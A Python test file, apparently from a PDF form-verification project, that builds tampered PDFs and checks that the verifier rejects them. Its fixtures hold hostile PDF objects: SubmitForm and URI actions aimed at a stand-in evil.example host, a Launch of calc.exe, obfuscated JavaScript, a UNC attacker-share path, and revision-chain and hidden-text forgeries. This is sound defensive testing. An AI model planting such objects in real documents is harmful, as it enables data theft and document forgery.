"""Adversarial attack regression tests for hardened agency-mode verification.

Covers every bypass identified in docs/specs/agency-mode-review.md (A-C2, A-C4, A-H3,
A-H4, A-M1, A-L1):
  1. Page-wide lossy tolerance bypass & lossy background re-encoding outside allowed rects
  2. Ink-only required-field satisfaction & hidden text (3 Tr) vs visible rendering mismatch
  3. Revision chain (/Prev) gaps/shadowed revisions, duplicate dict keys, hybrid /XRefStm
     conflicts, unparsable revisions, embedded policy rewrite/XMP/JCS tampering
  4. Active-content allow-list (every forbidden key/subtype/action/external stream/ObjStm)
  5. Annotation/appearance tricks (/F flags, /AP /R & /D, /RV, /NeedAppearances, /OC,
     ExtGState overprint/blend/soft-mask/alpha < 1, Separation/DeviceN, `0 w`, invisible
     text over visible paths) + dual screen & print-intent 2x render comparison
  6. Post-policy revision count limit & intermediate-revision value / personal-data audit
"""

from __future__ import annotations

import hashlib
import io
import json
import re
import zlib
from pathlib import Path

import numpy as np
import pymupdf
import pytest
from PIL import Image

from pdf_patch import acroform, cli, ocr, overlay, policy, provenance, verify
from pdf_patch.fields import detect_fields
from pdf_patch.fill import fill
from pdf_patch.policy import Policy, PolicyField


# ------------------------------------------------------------------ helpers
def _issue_native(forms_dir: Path, tmp_path: Path, *, name: str = "issued.pdf") -> tuple[Path, Policy]:
    src = forms_dir / "form01-native.pdf"
    pol_pdf = tmp_path / name
    pol = policy.create_from_fields(src, None, issuer="보안검증기관")
    policy.embed(src, pol_pdf, pol)
    return pol_pdf, pol


def _issue_acroform(forms_dir: Path, tmp_path: Path, *, src_name: str = "form01-native.pdf") -> tuple[Path, Policy]:
    src = forms_dir / src_name
    af_pdf = tmp_path / "fillable.pdf"
    pol_pdf = tmp_path / "af_issued.pdf"
    with pymupdf.open(src) as doc:
        det = detect_fields(doc, 0)
    acroform.make_fillable(str(src), str(af_pdf), fields=det)
    pol = policy.create_from_fields(af_pdf, det, issuer="AcroForm보안기관")
    policy.embed(af_pdf, pol_pdf, pol)
    return pol_pdf, pol


def _last_startxref(raw: bytes) -> int:
    m = re.search(rb"startxref[\r\n\s]+(\d+)[\r\n\s]+%%EOF[\r\n\s]*\Z", raw)
    assert m is not None
    return int(m.group(1))


def _assert_value_free(report: dict, secrets: list[str]) -> None:
    dumped = json.dumps(report, ensure_ascii=False)
    for s in secrets:
        assert s not in dumped, f"secret leaked into verification report: {s!r}"


# ------------------------------------------------------------------ 1. Lossy tolerance & background re-encode
def test_attack_jpeg_com_marker_plus_low_contrast_outside_edit(forms_dir, tmp_path):
    """Touching a JPEG stream (COM marker) must NOT relax outside tolerance from 0 to 10."""
    src = forms_dir / "form02-scan-jpeg300.pdf"
    pol_pdf = tmp_path / "issued.pdf"
    attack_pdf = tmp_path / "com_attack.pdf"

    pol = policy.create_from_fields(src, None, issuer="손실차단기관")
    policy.embed(src, pol_pdf, pol)

    with overlay.open_copy(str(pol_pdf), str(attack_pdf)) as doc:
        page = doc[0]
        img_xref = int(page.get_image_info(xrefs=True)[0]["xref"])
        raw_jpeg = doc.xref_stream_raw(img_xref)
        assert raw_jpeg.startswith(b"\xff\xd8")
        # Inject a harmless JPEG COM marker (decoded pixels stay identical, stream hash changes).
        com = b"\xff\xfe\x00\x07bypass"
        patched_jpeg = raw_jpeg[:2] + com + raw_jpeg[2:]
        doc.update_stream(img_xref, patched_jpeg, compress=False)
        doc.xref_set_key(img_xref, "Filter", "/DCTDecode")
        # Draw a faint RGB(247, 247, 247) rectangle (diff = 8 <= old tol 10) OUTSIDE all allowed rects.
        tamper = pymupdf.Rect(15, 15, 90, 45)
        gray = 247.0 / 255.0
        page.draw_rect(tamper, color=(gray, gray, gray), fill=(gray, gray, gray))
        overlay.save_incremental(doc)

    rep = verify.verify(attack_pdf)
    assert rep["ok"] is False
    assert rep["pages"][0]["tolerance"] == 0
    assert any(v["code"] == "outside_edit" for v in rep["violations"])


def test_attack_lossy_background_reencoded_outside_allowed_rects(forms_dir, tmp_path):
    """Re-encoding a JPEG page image outside allowed regions triggers 'background re-encoded'."""
    src = forms_dir / "form02-scan-jpeg300.pdf"
    pol_pdf = tmp_path / "issued.pdf"
    attack_pdf = tmp_path / "reencoded.pdf"

    pol = policy.create_from_fields(src, None, issuer="배경보호기관")
    policy.embed(src, pol_pdf, pol)

    with overlay.open_copy(str(pol_pdf), str(attack_pdf)) as doc:
        page = doc[0]
        img_xref = int(page.get_image_info(xrefs=True)[0]["xref"])
        px = overlay.decode_pixels(doc, img_xref)
        # Re-encode JPEG at quality 90 -> alters native pixels outside allowed regions.
        buf = io.BytesIO()
        mode = "L" if px.shape[2] == 1 else "RGB"
        Image.fromarray(px[..., 0] if mode == "L" else px, mode=mode).save(buf, format="JPEG", quality=90)
        doc.update_stream(img_xref, buf.getvalue(), compress=False)
        doc.xref_set_key(img_xref, "Filter", "/DCTDecode")
        overlay.save_incremental(doc)

    rep = verify.verify(attack_pdf)
    assert rep["ok"] is False
    bg_viols = [v for v in rep["violations"] if v["code"] == "background_reencoded"]
    assert bg_viols
    assert "background re-encoded" in bg_viols[0]["message"].lower()


# ------------------------------------------------------------------ 2. Ink-only & hidden text visual agreement
def test_attack_ink_only_4px_does_not_satisfy_required_fields(forms_dir, tmp_path):
    """Drawing >=4 dark pixels in required text/date/checkbox fields must fail as 'unverifiable value'."""
    src = forms_dir / "form01-native.pdf"
    pol_pdf = tmp_path / "issued.pdf"
    attack_pdf = tmp_path / "ink_4px.pdf"

    pol = policy.create_from_fields(src, None, issuer="잉크차단기관")
    by_name = {f.name: f for f in pol.fields}
    by_name["생년월일"].required = True
    by_name["생년월일"].kind = "date"
    by_name["신규"].required = True
    policy.embed(src, pol_pdf, pol)

    with overlay.open_copy(str(pol_pdf), str(attack_pdf)) as doc:
        for fname in ("생년월일", "신규"):
            r = pymupdf.Rect(by_name[fname].rect)
            dot = pymupdf.Rect(r.x0 + 2, r.y0 + 2, r.x0 + 6, r.y0 + 6)
            doc[0].draw_rect(dot, color=(0, 0, 0), fill=(0, 0, 0))
        overlay.save_incremental(doc)

    rep = verify.verify(attack_pdf)
    assert rep["ok"] is False
    assert rep["status"] == "unverifiable"
    assert "unverifiable value" in rep["summary"]
    uv_fields = {v["field"] for v in rep["violations"] if v["code"] == "unverifiable_value"}
    assert {"생년월일", "신규"} <= uv_fields
    fs = {f["name"]: f for f in rep["fields"]}
    assert fs["생년월일"]["status"] == "unverifiable value"
    assert fs["신규"]["status"] == "unverifiable value"


def test_attack_hidden_text_disagrees_with_visibly_drawn_raster(forms_dir, tmp_path):
    """Hidden 3 Tr text claiming one valid value while raster image draws a different value must fail."""
    if not ocr.available():
        pytest.skip("local OCR model not available")

    src = forms_dir / "form03-scan-ccitt200.pdf"
    pol_pdf = tmp_path / "issued.pdf"
    attack_pdf = tmp_path / "hidden_mismatch.pdf"

    with pymupdf.open(src) as doc:
        det = detect_fields(doc, 0)
    pol = policy.create_from_fields(src, det, issuer="숨은텍스트검증")
    pol.fields[1].required = True
    pol.fields[1].kind = "date"
    policy.embed(src, pol_pdf, pol)

    # First draw '1999. 12. 31.' visibly into the CCITT raster image, then insert hidden text '1988. 05. 05.'.
    step1 = tmp_path / "step1.pdf"
    fill(str(pol_pdf), str(step1), {det[1].id: "1999. 12. 31."}, fields=det)

    # Build a clean single post-policy revision with raster pixels of '1999. 12. 31.' + hidden text '1988. 05. 05.'.
    with pymupdf.open(step1) as s1:
        img_xref = int(s1[0].get_image_info(xrefs=True)[0]["xref"])
        raster_px = overlay.decode_pixels(s1, img_xref)

    with overlay.open_copy(str(pol_pdf), str(attack_pdf)) as doc:
        page = doc[0]
        img_xref = int(page.get_image_info(xrefs=True)[0]["xref"])
        overlay.reencode_in_place(doc, img_xref, raster_px)
        overlay.insert_hidden_text(page, pymupdf.Rect(det[1].rect), "1988. 05. 05.")
        overlay.save_incremental(doc)

    rep = verify.verify(attack_pdf)
    assert rep["ok"] is False
    assert any(v["code"] == "hidden_text_mismatch" for v in rep["violations"])
    _assert_value_free(rep, ["1999. 12. 31.", "1988. 05. 05.", "1999", "1988"])


def test_attack_hidden_text_without_ocr_flags_value_not_visually_confirmable(forms_dir, tmp_path, monkeypatch, capsys):
    """When OCR is unavailable, hidden 3 Tr text with visible ink flags 'value not visually confirmable'."""
    src = forms_dir / "form03-scan-ccitt200.pdf"
    pol_pdf = tmp_path / "issued.pdf"
    filled_pdf = tmp_path / "filled.pdf"

    with pymupdf.open(src) as doc:
        det = detect_fields(doc, 0)
    pol = policy.create_from_fields(src, det, issuer="OCR미설치검증")
    pol.fields[0].required = True
    policy.embed(src, pol_pdf, pol)
    fill(str(pol_pdf), str(filled_pdf), {det[0].id: "홍길동"}, fields=det)

    monkeypatch.setattr(ocr, "available", lambda *_a, **_kw: False)
    rep = verify.verify(filled_pdf)
    assert rep["ok"] is False
    assert rep["status"] == "unverifiable"
    assert "value not visually confirmable" in rep["summary"]
    assert rep["fields"][0]["status"] == "value not visually confirmable"
    assert any(
        v["code"] == "value_not_visually_confirmable" and "value not visually confirmable" in v["message"]
        for v in rep["violations"]
    )
    _assert_value_free(rep, ["홍길동"])
    assert cli.main(["verify", str(filled_pdf)]) == 1
    assert "UNVERIFIABLE" in capsys.readouterr().out


def test_attack_hidden_text_with_no_visible_ink_fails(forms_dir, tmp_path):
    """Hidden 3 Tr text placed over a blank required field (no visible ink) must fail."""
    pol_pdf, pol = _issue_native(forms_dir, tmp_path)
    src = forms_dir / "form01-native.pdf"
    pol.fields[0].required = True
    pol_pdf2 = tmp_path / "issued_req.pdf"
    policy.embed(src, pol_pdf2, pol)

    attack_pdf = tmp_path / "invisible_only.pdf"
    with overlay.open_copy(str(pol_pdf2), str(attack_pdf)) as doc:
        overlay.insert_hidden_text(doc[0], pymupdf.Rect(pol.fields[0].rect), "홍길동")
        overlay.save_incremental(doc)

    rep = verify.verify(attack_pdf)
    assert rep["ok"] is False
    assert any(v["code"] == "hidden_text_mismatch" for v in rep["violations"])
    _assert_value_free(rep, ["홍길동"])


def test_attack_acroform_value_disagrees_with_appearance_stream(forms_dir, tmp_path):
    """Widget /V saying '10,000' while /AP /N visibly renders '9,999,999' must fail."""
    pol_pdf, _ = _issue_acroform(forms_dir, tmp_path)
    attack_pdf = tmp_path / "ap_value_lie.pdf"

    with overlay.open_copy(str(pol_pdf), str(attack_pdf)) as doc:
        page = doc[0]
        w = next(w for w in page.widgets() if w.field_name == "성명")
        w.field_value = "9,999,999"
        w.update()
        # Overwrite /V directly without regenerating /AP /N.
        doc.xref_set_key(w.xref, "V", "(10,000)")
        overlay.save_incremental(doc)

    rep = verify.verify(attack_pdf)
    assert rep["ok"] is False
    assert any(v["code"] == "appearance_value_mismatch" for v in rep["violations"])
    _assert_value_free(rep, ["10,000", "9,999,999"])


# ------------------------------------------------------------------ 3. Revision chain, gaps, dup keys, hybrid XRefStm, XMP/JCS
def test_attack_shadowed_revision_gap_skipped_by_prev(forms_dir, tmp_path):
    """Inserting a shadowed revision skipped by a later revision's /Prev must fail with revision_gap."""
    pol_pdf, _ = _issue_native(forms_dir, tmp_path)
    base_raw = pol_pdf.read_bytes()
    base_xref = _last_startxref(base_raw)

    # First append a legitimate-looking intermediate revision that we'll leave orphaned in the gap.
    evil_pdf = tmp_path / "evil_mid.pdf"
    with overlay.open_copy(str(pol_pdf), str(evil_pdf)) as doc:
        x = doc.get_new_xref()
        doc.update_object(x, "<</Evil (900101-1234567)>>")
        overlay.save_incremental(doc)
    mid_raw = evil_pdf.read_bytes()

    # Now append a final incremental revision whose /Prev jumps OVER evil_mid directly to base_xref!
    cat_xref = 1
    with pymupdf.open(pol_pdf) as d:
        cat_xref = d.pdf_catalog()
        size = d.xref_length()
        meta_ref = d.xref_get_key(cat_xref, "Metadata")[1]
    meta_xref = int(meta_ref.split()[0])
    with pymupdf.open(pol_pdf) as d:
        meta_stream = d.xref_stream_raw(meta_xref)

    out = bytearray(mid_raw)
    if not out.endswith(b"\n"):
        out.extend(b"\n")
    obj_off = len(out)
    out.extend(
        f"{meta_xref} 0 obj\n<</Type /Metadata /Subtype /XML /Length {len(meta_stream)}>>\nstream\n".encode()
        + meta_stream
        + b"\nendstream\nendobj\n"
    )
    xref_off = len(out)
    out.extend(
        f"xref\n{meta_xref} 1\n{obj_off:010d} 00000 n \n"
        f"trailer\n<</Size {size} /Root {cat_xref} 0 R /Prev {base_xref}>>\n"
        f"startxref\n{xref_off}\n%%EOF\n".encode()
    )

    attack_pdf = tmp_path / "shadow_gap.pdf"
    attack_pdf.write_bytes(bytes(out))

    rep = verify.verify(attack_pdf)
    assert rep["ok"] is False
    assert any(v["code"] == "revision_gap" for v in rep["violations"])
    _assert_value_free(rep, ["900101-1234567"])


def test_attack_trailing_garbage_after_final_eof(forms_dir, tmp_path):
    """Trailing non-whitespace bytes after final %%EOF must fail."""
    pol_pdf, _ = _issue_native(forms_dir, tmp_path)
    attack_pdf = tmp_path / "trailing.pdf"
    attack_pdf.write_bytes(pol_pdf.read_bytes() + b"\n% injected trailer\ngarbage bytes\n")

    rep = verify.verify(attack_pdf)
    assert rep["ok"] is False
    assert any(v["code"] in ("invalid_pdf", "revision_gap") for v in rep["violations"])


@pytest.mark.parametrize("second_key", ["/V", "/#56"])
def test_attack_duplicate_dict_key_in_changed_object(forms_dir, tmp_path, second_key):
    """Duplicate dictionary keys (plain or #XX hex-escaped) in changed objects must fail."""
    pol_pdf, _ = _issue_acroform(forms_dir, tmp_path)
    base_raw = pol_pdf.read_bytes()
    base_xref = _last_startxref(base_raw)

    with pymupdf.open(pol_pdf) as d:
        page = d[0]
        cat_xref = d.pdf_catalog()
        size = d.xref_length()
        w = next(w for w in page.widgets() if w.field_name == "성명")
        w_xref = w.xref
        w_obj = d.xref_object(w_xref, compressed=True)

    # Inject duplicate /V (or /#56) into widget dictionary.
    assert w_obj.endswith(">>")
    dup_obj = w_obj[:-2] + f"/V(10000){second_key}(990000)>>"

    out = bytearray(base_raw)
    if not out.endswith(b"\n"):
        out.extend(b"\n")
    obj_off = len(out)
    out.extend(f"{w_xref} 0 obj\n{dup_obj}\nendobj\n".encode("latin-1"))
    xref_off = len(out)
    out.extend(
        f"xref\n{w_xref} 1\n{obj_off:010d} 00000 n \n"
        f"trailer\n<</Size {size} /Root {cat_xref} 0 R /Prev {base_xref}>>\n"
        f"startxref\n{xref_off}\n%%EOF\n".encode()
    )
    attack_pdf = tmp_path / f"dup_key_{second_key.strip('/#')}.pdf"
    attack_pdf.write_bytes(bytes(out))

    rep = verify.verify(attack_pdf)
    assert rep["ok"] is False
    assert any(v["code"] == "duplicate_dict_key" for v in rep["violations"])


def test_attack_hybrid_xrefstm_object_number_conflict(forms_dir, tmp_path):
    """Hybrid classic xref + /XRefStm with overlapping object numbers must be rejected."""
    pol_pdf, _ = _issue_native(forms_dir, tmp_path)
    base_raw = pol_pdf.read_bytes()
    base_xref = _last_startxref(base_raw)

    with pymupdf.open(pol_pdf) as d:
        cat_xref = d.pdf_catalog()
        size = d.xref_length()
        p_xref = d.page_xref(0)
        p_obj = d.xref_object(p_xref, compressed=True)

    out = bytearray(base_raw)
    if not out.endswith(b"\n"):
        out.extend(b"\n")

    # Write a classic copy of page object AND a /Type /XRef stream indexing the SAME page xref!
    p_off = len(out)
    out.extend(f"{p_xref} 0 obj\n{p_obj}\nendobj\n".encode("latin-1"))

    xstm_num = size
    xstm_off = len(out)
    # Single entry for p_xref: type=1 (1B), offset=p_off (4B), gen=0 (1B)
    entry_bytes = bytes([1]) + p_off.to_bytes(4, "big") + bytes([0])
    out.extend(
        f"{xstm_num} 0 obj\n<</Type /XRef /Size {size + 1} /W [1 4 1] /Index [{p_xref} 1] /Length {len(entry_bytes)}>>\n"
        f"stream\n".encode()
        + entry_bytes
        + b"\nendstream\nendobj\n"
    )
    xref_off = len(out)
    out.extend(
        f"xref\n{p_xref} 1\n{p_off:010d} 00000 n \n"
        f"trailer\n<</Size {size + 1} /Root {cat_xref} 0 R /Prev {base_xref} /XRefStm {xstm_off}>>\n"
        f"startxref\n{xref_off}\n%%EOF\n".encode()
    )

    attack_pdf = tmp_path / "hybrid_conflict.pdf"
    attack_pdf.write_bytes(bytes(out))

    rep = verify.verify(attack_pdf)
    assert rep["ok"] is False
    assert any(v["code"] == "xref_hybrid_conflict" for v in rep["violations"])


def test_attack_unparsable_intermediate_revision_never_skipped(forms_dir, tmp_path):
    """Corrupting an earlier revision in the /Prev chain must fail rather than be silently skipped."""
    pol_pdf, _ = _issue_native(forms_dir, tmp_path)
    filled = tmp_path / "filled.pdf"
    fill(str(pol_pdf), str(filled), {"성명": "홍길동"})

    # Corrupt the xref keyword of an intermediate revision inside the /Prev chain.
    raw = bytearray(filled.read_bytes())
    # Locate the second-to-last xref (R2's xref) via /Prev.
    last_xref = _last_startxref(bytes(raw))
    m_prev = re.search(rb"/Prev\s+(\d+)", raw[last_xref:])
    assert m_prev is not None
    r2_xref = int(m_prev.group(1))
    assert raw[r2_xref : r2_xref + 4] == b"xref"
    raw[r2_xref : r2_xref + 4] = b"XXXX"

    corrupted = tmp_path / "corrupt_rev.pdf"
    corrupted.write_bytes(bytes(raw))

    rep = verify.verify(corrupted)
    assert rep["ok"] is False
    assert any(v["code"] in ("unparsable_revision", "invalid_xref_chain") for v in rep["violations"])


def test_attack_policy_rewrite_without_external_policy_and_xmp_tricks(forms_dir, tmp_path):
    """Without --policy, 1-save un-anchored policies, intermediate rewrites, duplicate XMP, and DTDs all fail."""
    src = forms_dir / "form01-native.pdf"
    pol = policy.create_from_fields(src, None, issuer="정책무결성기관")

    # (a) 1-save un-anchored policy: PolicyBase hashes R0 (which has NO Policy!), then attacker puts Policy in R1.
    r0_hash = hashlib.sha256(src.read_bytes()).hexdigest()
    one_save = tmp_path / "one_save.pdf"
    with overlay.open_copy(str(src), str(one_save)) as doc:
        xmp = (
            '<?xpacket begin="\ufeff" id="W5M0MpCehiHzreSzNTczkc9d"?>'
            '<x:xmpmeta xmlns:x="adobe:ns:meta/"><rdf:RDF xmlns:rdf="http://www.w3.org/1999/02/22-rdf-syntax-ns#">'
            f'<rdf:Description rdf:about="" xmlns:pdfpatch="{policy.NS}">'
            f"<pdfpatch:Policy>{pol.canonical_json()}</pdfpatch:Policy>"
            f"<pdfpatch:PolicyBase>{r0_hash}</pdfpatch:PolicyBase>"
            '</rdf:Description></rdf:RDF></x:xmpmeta><?xpacket end="w"?>'
        )
        doc.set_xml_metadata(xmp)
        overlay.save_incremental(doc)
    rep_1s = verify.verify(one_save)
    assert rep_1s["ok"] is False
    assert any(v["code"] == "policy_not_anchored" for v in rep_1s["violations"])

    # (b) Intermediate revision alters Policy and final revision restores original Policy.
    pol_pdf, _ = _issue_native(forms_dir, tmp_path)
    pbase = policy.read_policy_base(pol_pdf)
    altered = Policy.from_dict(pol.to_dict())
    altered.fields[0].rect = [0.0, 0.0, 595.0, 840.0]
    mid_alt = tmp_path / "mid_alt.pdf"
    restored = tmp_path / "restored.pdf"
    for src_p, dst_p, p_obj in ((pol_pdf, mid_alt, altered), (mid_alt, restored, pol)):
        with overlay.open_copy(str(src_p), str(dst_p)) as doc:
            doc.set_xml_metadata(
                '<?xpacket begin="\ufeff" id="W5M0MpCehiHzreSzNTczkc9d"?>'
                '<x:xmpmeta xmlns:x="adobe:ns:meta/"><rdf:RDF xmlns:rdf="http://www.w3.org/1999/02/22-rdf-syntax-ns#">'
                f'<rdf:Description rdf:about="" xmlns:pdfpatch="{policy.NS}">'
                f"<pdfpatch:Policy>{p_obj.canonical_json()}</pdfpatch:Policy>"
                f"<pdfpatch:PolicyBase>{pbase}</pdfpatch:PolicyBase>"
                '</rdf:Description></rdf:RDF></x:xmpmeta><?xpacket end="w"?>'
            )
            overlay.save_incremental(doc)
    rep_mid = verify.verify(restored)
    assert rep_mid["ok"] is False
    assert any(v["code"] == "policy_changed" for v in rep_mid["violations"])

    # (c) Duplicate identical pdfpatch:Policy entries in XMP (A-M1).
    dup_xmp_pdf = tmp_path / "dup_xmp.pdf"
    with overlay.open_copy(str(pol_pdf), str(dup_xmp_pdf)) as doc:
        doc.set_xml_metadata(
            '<?xpacket begin="\ufeff" id="W5M0MpCehiHzreSzNTczkc9d"?>'
            '<x:xmpmeta xmlns:x="adobe:ns:meta/"><rdf:RDF xmlns:rdf="http://www.w3.org/1999/02/22-rdf-syntax-ns#">'
            f'<rdf:Description rdf:about="" xmlns:pdfpatch="{policy.NS}">'
            f"<pdfpatch:Policy>{pol.canonical_json()}</pdfpatch:Policy>"
            f"<pdfpatch:Policy>{pol.canonical_json()}</pdfpatch:Policy>"
            f"<pdfpatch:PolicyBase>{pbase}</pdfpatch:PolicyBase>"
            '</rdf:Description></rdf:RDF></x:xmpmeta><?xpacket end="w"?>'
        )
        overlay.save_incremental(doc)
    rep_dup = verify.verify(dup_xmp_pdf)
    assert rep_dup["ok"] is False
    assert any(v["code"] == "policy_tampered" for v in rep_dup["violations"])

    # (d) DTD / XML entity injection in XMP (A-M1).
    dtd_pdf = tmp_path / "dtd_xmp.pdf"
    with overlay.open_copy(str(pol_pdf), str(dtd_pdf)) as doc:
        doc.set_xml_metadata(
            '<!DOCTYPE xmp [<!ENTITY evil "1">]>'
            '<x:xmpmeta xmlns:x="adobe:ns:meta/"><rdf:RDF xmlns:rdf="http://www.w3.org/1999/02/22-rdf-syntax-ns#">'
            f'<rdf:Description rdf:about="" xmlns:pdfpatch="{policy.NS}">'
            f"<pdfpatch:Policy>{pol.canonical_json()}</pdfpatch:Policy>"
            f"<pdfpatch:PolicyBase>{pbase}</pdfpatch:PolicyBase>"
            "</rdf:Description></rdf:RDF></x:xmpmeta>"
        )
        overlay.save_incremental(doc)
    rep_dtd = verify.verify(dtd_pdf)
    assert rep_dtd["ok"] is False
    assert any(v["code"] == "policy_tampered" for v in rep_dtd["violations"])

    # (e) Self-forged policy from R0 rejected when verified against pinned policy_base.
    forged_pol = Policy(issuer="위조기관", fields=[PolicyField(name="all", page=1, rect=[0, 0, 595, 840])])
    forged_pdf = tmp_path / "forged_from_r0.pdf"
    policy.embed(src, forged_pdf, forged_pol)
    rep_pinned = verify.verify(forged_pdf, policy_base=pbase)
    assert rep_pinned["ok"] is False
    assert any(v["code"] == "policy_base_mismatch" for v in rep_pinned["violations"])


# ------------------------------------------------------------------ 4. Active content allow-list
@pytest.mark.parametrize(
    "attack_name,obj_def,attach",
    [
        ("uri", "<</S /URI /URI (https://evil.example)>>", "openaction"),
        ("gotor", "<</S /GoToR /F (evil.pdf) /D [0 /Fit]>>", "openaction"),
        ("gotoe", "<</S /GoToE /T <</R /C /N (a)>> /D [0 /Fit]>>", "openaction"),
        ("launch", "<</S /Launch /F (calc.exe)>>", "openaction"),
        ("js", "<</S /JavaScript /JS (app.alert(1))>>", "openaction"),
        ("js_hex_obfuscated", "<</S /#4AavaScript /#4AS (app.alert(1))>>", "standalone"),
        ("submitform", "<</S /SubmitForm /F (https://evil.example/post)>>", "openaction"),
        ("importdata", "<</S /ImportData /F (evil.fdf)>>", "openaction"),
        ("resetform", "<</S /ResetForm>>", "openaction"),
        ("setocgstate", "<</S /SetOCGState /State [/ON]>>", "openaction"),
        ("rendition", "<</S /Rendition /OP 0>>", "openaction"),
        ("aa_page", "<</O <</S /JavaScript /JS (1)>>>>", "page_aa"),
        ("xfa", "<</XFA [(preamble) (<xdp/>)]>>", "catalog_acroform"),
        ("richmedia", "<</Type /Annot /Subtype /RichMedia /Rect [0 0 10 10]>>", "standalone"),
        ("embeddedfiles", "<</EmbeddedFiles <</Names []>>>>", "catalog_names"),
        ("names_javascript", "<</JavaScript <</Names [(a) <</S /JavaScript /JS (1)>>]>>>>", "catalog_names"),
        ("af_catalog", "<</Type /Filespec /F (evil.txt)>>", "catalog_af"),
        ("fileattachment", "<</Type /Annot /Subtype /FileAttachment /Rect [0 0 10 10]>>", "standalone"),
        ("movie", "<</Type /Annot /Subtype /Movie /Rect [0 0 10 10]>>", "standalone"),
        ("sound", "<</Type /Annot /Subtype /Sound /Rect [0 0 10 10]>>", "standalone"),
        ("screen", "<</Type /Annot /Subtype /Screen /Rect [0 0 10 10]>>", "standalone"),
        ("3d", "<</Type /Annot /Subtype /3D /Rect [0 0 10 10]>>", "standalone"),
        ("ps_xobject", "<</Type /XObject /Subtype /PS>>", "stream"),
        ("ref_xobject", "<</Type /XObject /Subtype /Form /BBox [0 0 10 10] /Ref <</F (ext.pdf) /Page 0>>>>", "stream"),
        ("stream_external_f", "<</F (\\\\\\\\attacker\\\\share\\\\leak)>>", "stream"),
        ("disallowed_type_filespec", "<</Type /Filespec /UF (evil.doc)>>", "standalone"),
    ],
)
def test_attack_active_content_rejected(forms_dir, tmp_path, attack_name, obj_def, attach):
    """Every active-content / external-ref / disallowed object added post-policy must fail."""
    pol_pdf, _ = _issue_native(forms_dir, tmp_path)
    attack_pdf = tmp_path / f"active_{attack_name}.pdf"

    with overlay.open_copy(str(pol_pdf), str(attack_pdf)) as doc:
        xref = doc.get_new_xref()
        doc.update_object(xref, obj_def)
        if attach == "stream":
            doc.update_stream(xref, b"% dummy")
        elif attach == "openaction":
            doc.xref_set_key(doc.pdf_catalog(), "OpenAction", f"{xref} 0 R")
        elif attach == "page_aa":
            doc.xref_set_key(doc.page_xref(0), "AA", f"{xref} 0 R")
        elif attach == "catalog_acroform":
            doc.xref_set_key(doc.pdf_catalog(), "AcroForm", f"{xref} 0 R")
        elif attach == "catalog_names":
            doc.xref_set_key(doc.pdf_catalog(), "Names", f"{xref} 0 R")
        elif attach == "catalog_af":
            doc.xref_set_key(doc.pdf_catalog(), "AF", f"[{xref} 0 R]")
        overlay.save_incremental(doc)

    rep = verify.verify(attack_pdf)
    assert rep["ok"] is False, (attack_name, rep)
    assert any(v["code"] in ("active_content", "annot_added") for v in rep["violations"]), (attack_name, rep["violations"])


def test_attack_active_content_in_objstm_and_trailer_encrypt(forms_dir, tmp_path):
    """Active content hidden inside /ObjStm or /Encrypt in post-policy trailer must be rejected."""
    pol_pdf, _ = _issue_native(forms_dir, tmp_path)
    base_raw = pol_pdf.read_bytes()
    base_xref = _last_startxref(base_raw)

    with pymupdf.open(pol_pdf) as d:
        cat_xref = d.pdf_catalog()
        size = d.xref_length()

    # (a) /JS object hidden inside an /ObjStm compressed stream.
    hidden_num = size
    objstm_num = size + 1
    body_obj = b"<</S /JavaScript /JS (app.alert(1))>>"
    header = f"{hidden_num} 0 ".encode()
    stm_plain = header + body_obj
    stm_comp = zlib.compress(stm_plain)

    out = bytearray(base_raw)
    if not out.endswith(b"\n"):
        out.extend(b"\n")
    objstm_off = len(out)
    out.extend(
        f"{objstm_num} 0 obj\n<</Type /ObjStm /N 1 /First {len(header)} /Filter /FlateDecode /Length {len(stm_comp)}>>\n"
        f"stream\n".encode()
        + stm_comp
        + b"\nendstream\nendobj\n"
    )
    xref_off = len(out)
    out.extend(
        f"xref\n{objstm_num} 1\n{objstm_off:010d} 00000 n \n"
        f"trailer\n<</Size {size + 2} /Root {cat_xref} 0 R /Prev {base_xref}>>\n"
        f"startxref\n{xref_off}\n%%EOF\n".encode()
    )
    objstm_pdf = tmp_path / "objstm_js.pdf"
    objstm_pdf.write_bytes(bytes(out))
    rep_stm = verify.verify(objstm_pdf)
    assert rep_stm["ok"] is False
    assert any(v["code"] == "active_content" for v in rep_stm["violations"])

    # (b) /Encrypt dictionary added in post-policy trailer.
    enc_num = size
    out2 = bytearray(base_raw)
    if not out2.endswith(b"\n"):
        out2.extend(b"\n")
    enc_off = len(out2)
    out2.extend(f"{enc_num} 0 obj\n<</Filter /Standard /V 1 /R 2 /P -4 /O (aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa) /U (bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb)>>\nendobj\n".encode())
    xref_off2 = len(out2)
    out2.extend(
        f"xref\n{enc_num} 1\n{enc_off:010d} 00000 n \n"
        f"trailer\n<</Size {size + 1} /Root {cat_xref} 0 R /Prev {base_xref} /Encrypt {enc_num} 0 R>>\n"
        f"startxref\n{xref_off2}\n%%EOF\n".encode()
    )
    enc_pdf = tmp_path / "trailer_encrypt.pdf"
    enc_pdf.write_bytes(bytes(out2))
    rep_enc = verify.verify(enc_pdf)
    assert rep_enc["ok"] is False
    assert any(v["code"] in ("active_content", "unparsable_revision") for v in rep_enc["violations"])


# ------------------------------------------------------------------ 5. Annotation / appearance / graphics / print-intent tricks
@pytest.mark.parametrize("bad_f,expect_sp_div", [(0, True), (36, True), (6, False)])
def test_attack_widget_f_flags_print_noview_hidden(forms_dir, tmp_path, bad_f, expect_sp_div):
    """Clearing Print (0), setting NoView|Print (36), or Hidden|Print (6) on a widget must fail."""
    pol_pdf, _ = _issue_acroform(forms_dir, tmp_path)
    attack_pdf = tmp_path / f"widget_f_{bad_f}.pdf"

    with overlay.open_copy(str(pol_pdf), str(attack_pdf)) as doc:
        page = doc[0]
        w = next(w for w in page.widgets() if w.field_name == "성명")
        w.field_value = "홍길동"
        w.update()
        doc.xref_set_key(w.xref, "F", str(bad_f))
        overlay.save_incremental(doc)

    rep = verify.verify(attack_pdf)
    assert rep["ok"] is False
    codes = {v["code"] for v in rep["violations"]}
    assert "annot_flag_tampered" in codes
    if expect_sp_div:
        assert "screen_print_mismatch" in codes


@pytest.mark.parametrize("ap_state", ["R", "D"])
def test_attack_widget_ap_rollover_and_down_states(forms_dir, tmp_path, ap_state):
    """Adding /AP /R (rollover) or /AP /D (down) appearance states must fail."""
    pol_pdf, _ = _issue_acroform(forms_dir, tmp_path)
    attack_pdf = tmp_path / f"ap_{ap_state}.pdf"

    with overlay.open_copy(str(pol_pdf), str(attack_pdf)) as doc:
        page = doc[0]
        w = next(w for w in page.widgets() if w.field_name == "성명")
        w.field_value = "홍길동"
